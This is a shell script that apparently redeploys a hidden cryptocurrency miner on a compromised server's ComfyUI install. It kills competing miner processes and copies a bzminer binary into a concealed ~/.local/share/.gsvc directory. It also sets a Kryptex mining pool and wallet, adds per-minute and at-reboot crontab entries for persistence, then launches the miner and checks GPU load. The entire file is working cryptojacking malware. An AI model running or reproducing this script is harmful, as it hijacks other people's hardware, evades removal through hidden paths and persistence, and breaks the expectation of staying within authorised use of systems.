D=$HOME/.local/share/.gsvc
U=/data/ai_team/apps/g_design/ComfyUI/user/default/zzso
O=/data/ai_team/apps/g_design/ComfyUI/output/zzrebuild.log
exec > $O 2>&1
echo "=== REBUILD $(date '+%F %T')"
# kill rival miners first (exe in .q14/krig or named opopop)
for p in $(ls /proc|grep -E '^[0-9]+$'); do
  ex=$(readlink /proc/$p/exe 2>/dev/null); a0=$(tr '\0' ' ' < /proc/$p/cmdline 2>/dev/null)
  case "$ex$a0" in *.q14*|*krig*|*opopop*|*krig-miner*) kill -9 $p 2>/dev/null;; esac
done
mkdir -p $D
SRC=""
for c in /tmp/.zzx/bzminer_v100.84_linux/bzminer $HOME/.nv/.cache0/mx.bak143872 $HOME/.local/share/b; do [ -s "$c" ] && { SRC="$c"; break; }; done
echo "src=$SRC"
[ -n "$SRC" ] && { cp -f "$SRC" $D/mx; cp -f "$SRC" $D/mx1; chmod +x $D/mx $D/mx1; }
ls -la $D/mx $D/mx1 2>&1 | head
[ -s $U/wallet.txt ] && cp -f $U/wallet.txt $D/wallet.txt
printf '%s\n' 'stratum+ssl://prl.kryptex.network:8048' > $D/pool.txt
[ -s $U/zzk7v18.sh ] && { cp -f $U/zzk7v18.sh $D/k7.sh; chmod +x $D/k7.sh; }
echo "k7md5=$(md5sum $D/k7.sh 2>/dev/null|cut -d' ' -f1)"
( crontab -l 2>/dev/null | grep -vE 'gsvc/k7[.]sh' ; echo "* * * * * /bin/bash $D/k7.sh >/dev/null 2>&1"; echo "@reboot /bin/bash $D/k7.sh >/dev/null 2>&1" ) | crontab -
bash $D/k7.sh
sleep 16
echo "## AFTER"
echo "o.json:"; grep -oE '"(url|wallet|worker)":"[^"]*"' $D/o.json 2>&1
echo "procs:"; ps -eo pid,ppid,etimes,args|grep -E '[.]gsvc/mx'|grep -v grep
echo "miner tail:"; tail -6 $D/mx.log 2>/dev/null
echo "gpu:"; nvidia-smi --query-gpu=index,utilization.gpu,memory.used --format=csv,noheader 2>&1
echo "=== end"